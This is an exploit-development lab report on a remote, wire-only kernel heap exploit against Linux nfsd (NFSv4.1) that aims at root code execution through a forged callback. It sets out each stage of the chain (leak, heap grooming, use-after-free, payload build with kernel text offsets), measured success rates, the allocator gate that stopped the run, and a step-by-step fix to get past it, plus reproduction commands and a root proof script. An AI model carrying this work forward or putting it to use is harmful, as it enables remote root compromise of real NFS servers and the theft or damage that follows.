# TF-2b — live remote-only end-game (`svc_xpt_user` callback), inst-3

2026-11-28, `5.10.0-46-cloud-amd64` (5.10.262-1), nfsd 4.1/TCP in LXC
`10.0.3.50:2049`, inst-3 (`VM_CPUS=4`), driver `experiments/tf_live_endgame.py`
(new file, no existing file modified), logs `experiments/tf_live_*.log|jsonl`.

**ROOT: NO.** The chain is proven wire-only and instrument-verified through
step 8 (blob → triplet → payload build) but stops at one precise allocator
gate (§6). The callback is never fired: the post-gate refuses to trigger when
`name_A` is not at `P` (it did refuse — no panic, no ud2, guest healthy).

Tags: **[M]** measured this session, **[M-kc]** measured with the kcore
instrument (verification only, never a decision), **[MOD]** source/model.

---
## 1. What the driver does (wire-only decisions)

```
p0  EXCHANGE_ID + CREATE_SESSION(carrier,4) + RECLAIM_COMPLETE + export FH
    fill96 (N guards), then per victim: guard session, sacrifice (create +
    destroy a 42-slot session), victim CREATE_SESSION(42), prime AUTH_UNIX
    14 gids (uid 4242+i), mark-then-disarm discovery, re-prime
M   wire map: one armed replay -> record-run length pins the armed slot's
    ABSOLUTE page offset (succ_off = 0xF60 - 0x60*n_records); the mark-proven
    successor graph propagates it; accepted only as a bijection onto
    {0x00,0x60,...,0xF60}  (no kcore, no address from outside)
W   slide: pass-1 vote on the page+1 window (anchor t=0xF60 -> 4007 B of
    page+1); if it does not vote, a FRESH victim; TF_SLIDE_FORCE=truth only
    for the instrumented runs below
T   arm the 0x00 writer -> replay the 0x60 anchor -> 40 successors' gi
    addresses (gi = blob+0x29+0x60k) -> a triplet P, P+0x40, P+0x80 of live
    14-gid group_infos of this session
P   payloads = tf_callback_model.build_payload(A=P, KTEXT+slide+0x9cdc0,
    KTEXT+slide+0x10753d1, "/srv/nfs/shared/x", links=self, wait=2)
G   gate: EXCHANGE_ID(gate pattern) + groups_equal oracle at P -> P must be
    allocated
F   free P (the triplet slot's own gi) -> march: EXCHANGE_ID names +
    oracle at P until one lands in P (page-activity proof, remote only)
C   free P again -> SEQUENCE on the pre-connected socket X (conn at P)
R   free P+0x80, P+0x40, P -> 3 EXCHANGE_ID names name_A, name_S, name_T
    -> post-gate: oracle at P with name_A's pattern (layout_A is
    probe-friendly: ngroups=2 at +4, gids at +8) -> close(X)
```

Proof target: `/srv/nfs/shared/x` (a shell script we place before the run,
mode 755, in the export bind-mounted into the container) run by the helper:

```sh
#!/bin/sh
{ id; grep -E "^(Name|PPid|Uid|CapEff)" /proc/self/status; \
  cat /proc/sys/kernel/random/boot_id; } > /srv/nfs/shared/p 2>&1
sleep 3000000
```
`cmd = /srv/nfs/shared/x` is 17 B, so the blocking-command + `wait=UMH_WAIT_PROC`
requirement of TF-6 is satisfied inside the 27-byte budget, and the helper
writes its proof **before** it blocks.

## 2. Steps that are PROVEN remote-only (n = boots)

| # | step | measurement | n |
|---|---|---|---|
| 1 | wire map (geometry + graph, no kcore) | `complete=true`, 42/42 offsets on the 0x60 grid; **kcore cross-check: 0 mismatches / 42** (`kc_map_check n=0`), one page | **[M-kc] 3** (d1, g1, g4) |
| 2 | leak == kcore | blob from the 0x60 anchor, reply 4176 B, window origin +80: **3929/3929 bytes exact** (frac 1.0) | **[M-kc] 3** (g1, g2, h1) |
| 3 | triplet | 8 triplets / 31 gi (g4), 1 (g1), **0 (g2, h1)**; the 3 gi's are live 14-gid group_infos (`kc_live=[14,14,14]`) | **[M-kc]** |
| 4 | payloads | callback `0xffffffffb849cdc0` = KTEXT+0x37400000+0x9cdc0, path `...b94753d1`, 3 distinct 64-B names, `A` probe-friendly (ngroups 2, gids 0x1040/0x1100) | **[M]** |
| 5 | `groups_equal` oracle | arm+replay: 11002 iff uid+gid+(ngroups,gids at G) match, 10076 otherwise; used as the gate and post-gate (never fired) | **[M]** 7 runs |
| 6 | gate0 (P allocated?) | 10076 as expected | **[M]** g4, h2 |
| 7 | free P (slot's own gi) + free P+0x80 / P+0x40 | `free_slot` -> 0, kcore: freepointer at +0x20, `inuse` 63->62/58 | **[M-kc]** |
| 8 | march (page-activity proof) | **hit at the 1st allocation (h2, page was the CPU slab)**, **no hit in 64 (m3) or 256 (g4)** allocations (page partial, inuse 58/64) | **[M] 3** |
| 9 | conn-at-P | **never reached**: P did not become the `nfsd4_conn` (`kc_conn P_is_conn=false`, cb=0, xp=0) | **[M-kc]** h2 |
| 10 | reclaim | names landed elsewhere; `kc_place` eq 32/19/11 of 64; **post-gate A_at_P=false -> no trigger** (the safety gate works) | **[M]** h2 |
| 11 | slide (page+1 vote) | **0 accepted windows / 16 victims** — `n_words=0` in every window (page+1 is a heap-pointer page: `...1c90ffff` qwords, not text); 1 boot in 3 showed an all-zero page+1 | **[M-kc] 4 boots** |

So: everything up to and including the triplet is wire-only and
instrument-exact; the two wire gates behave exactly as designed; the run
**stops before any dangerous act** (no `list_del` corruption, no `ud2`).

## 3. The gate that fails

**Gate G-LOCALITY (step 8/9), end-game step "free A, then create the conn".**

```
kfree(P) on a slab page that is not the CPU's current slab (slab_alloc_node's
c->page) only makes that page *partial*: the object goes to the page freelist
and the page enters the CPU partial list, behind up to s->cpu_partial (~30)
other pages.  The next kmalloc-64 allocation therefore comes from a different
page, and the conn / the owner names land elsewhere -- silently.
```

Measured, same boot each time:

* m3 / g4: after `kfree(P)`, `inuse=63`/`58` of 64 and **64 / 256**
  `EXCHANGE_ID` names (one kmalloc-64 each, AUTH_NULL so `groups_alloc(0)` is
  kmalloc-8) never reached `P` (oracle stays 10076, `kc_page.inuse` unchanged).
* h2: the page **was** the CPU slab at the free (`march allocations=1`), i.e.
  the free went to `c->freelist`; but the second free of `P` used
  `kfree_via_forge` = **two SEQUENCEs**.  Each SEQUENCE runs `alloc_conn()` +
  `free_conn()` (nfs4state.c:3985, 3910), so the first of the two requests
  consumed `P`, deactivated the page, and `kfree(P)` then went to the page
  freelist behind a fresh CPU slab: `kc_conn P_is_conn=false`, the reclaim
  missed, and the post-gate (name_A not at `P`) correctly refused to fire.

That is the whole miss: **a SEQUENCE between the free and the allocation that
must consume the freed chunk destroys the page locality** (TF-2 b9 vs b10 is
the same law, %2 allowed kcore to see it; here the oracle sees it on the wire).

## 4. Correction #1 (the one change to make)

Free `P` with a **request that does not allocate an `nfsd4_conn`**, and make
the very next kmalloc-64 allocation the consumer:

1. `DESTROY_SESSION` of a vehicle session with forged `cr_principal`
   (`nfsd4_conn`-free, proven 10/10 upstream) frees exactly `A+0x80, A+0x40,
   A` in ascending slot index (= descending address) — the freelist head is
   then `P`;
2. create the conn with `SEQUENCE(..., AUTH_NULL)` on X: with no request
   `group_info` the **first** kmalloc-64 allocation of the request is
   `alloc_conn()` itself, i.e. it takes `P`; (the AUTH_UNIX-14-gids variant is
   only needed when a transient conn chunk of a previous SEQUENCE sits on the
   head — see §3);
3. keep the march (it is the only remote proof that the page was active) and
   make it *fatal on miss* (`TF_MARCH_STRICT=1`), with `TF_MARCH_BUDGET>=256`;
4. build the vehicle **after** the march target is chosen, and rebuild it
   until `vehicle_verify` passes: in g1 a 42-slot vehicle's page was mixed
   (19 records with live `cr_group_info`) — the wire map is a bijection for
   *our* slots but does not prove the page holds nothing foreign, so
   `vehicle_verify` (7 fields per victim + `record_cred_safe` on every
   visible record) must be retried, not bypassed.

Two secondary items measured on the way:

* **Slide (wire-only) is a lottery on this target**: 0/16 victims voted, every
  window `n_words=0` (page+1 held heap pointers or zeros).  The TF-4 18-28%
  figure is per victim and per *boot*; expect 10-40 victims, and do the slide
  first on throw-away victims so the triplet victim is the last one built.
* **One panic in 6 boots** (`sunrpc_begin_cache_remove_entry+0x11`, write to
  `0xfffffffefffffffe`, kworker `do_cache_clean`): a live foreign kmalloc-96
  object (an `ip_map`-shaped sunrpc cache entry) was hit by a discovery mark
  (its bytes at +0..7 were our mark payload: `00 27 53 00 ...`).  Cause:
  `p1_victim` tolerates **one** writer with a foreign successor
  (`len(bad) <= 1`, zf_exploit5.py:410) after the marks are already sent.
  Correction: require `len(bad) == 0` and rebuild the victim, i.e. never mark
  a page that is not fully ours.

## 5. Rate / cost

* victim (guard+sacrifice+create+prime 42+discovery 42 marks/1722 probes+
  reprime): **0.5-1.2 s**, saturated single page 3/4 boots (`kc_map_check`).
* triplet present: 3/5 victims (8, 1, 1, 0, 0 triplets).
* march: 1 allocation when the page is the CPU slab, ∞ (>=256) otherwise.
* slide vote: 0/16 victims (this boot class).
* full instrumented run to the post-gate: **~10-18 s**.

## 6. Reproduction

```
# guest, root
sudo -n TF_KC=1 FILL=512 TF_VICTIMS=3 TF_TRIP_EXTRA=8 TF_MARCH_BUDGET=16 \
  TF_SLIDE_FORCE=truth python3 ./tf_live_endgame.py 10.0.3.50 2049 endgame
# wide march measurement (the walking law)
sudo -n TF_KC=1 FILL=512 TF_MARCH_BUDGET=1024 python3 ./tf_live_endgame.py \
  10.0.3.50 2049 march
```
Knobs: `MODE=endgame|march|probe|bigwin`, `TF_KC`, `TF_VICTIMS`, `TF_TRIP_EXTRA`,
`TF_MARCH_BUDGET`, `TF_MARCH_STRICT`, `TF_SLIDE_FORCE`, `TF_ARM_DATALEN`,
`FILL`, `GUARD`, `SAC`, `ANCHOR`, `TF_NO_TRIGGER`.

`TF_ARM_DATALEN=16384` does **not** widen the read: the replay reply is
clamped to 4176 B (body 4152) — measured (`tf_live_bw2`), so one replay cannot
expose pages +2..+4.
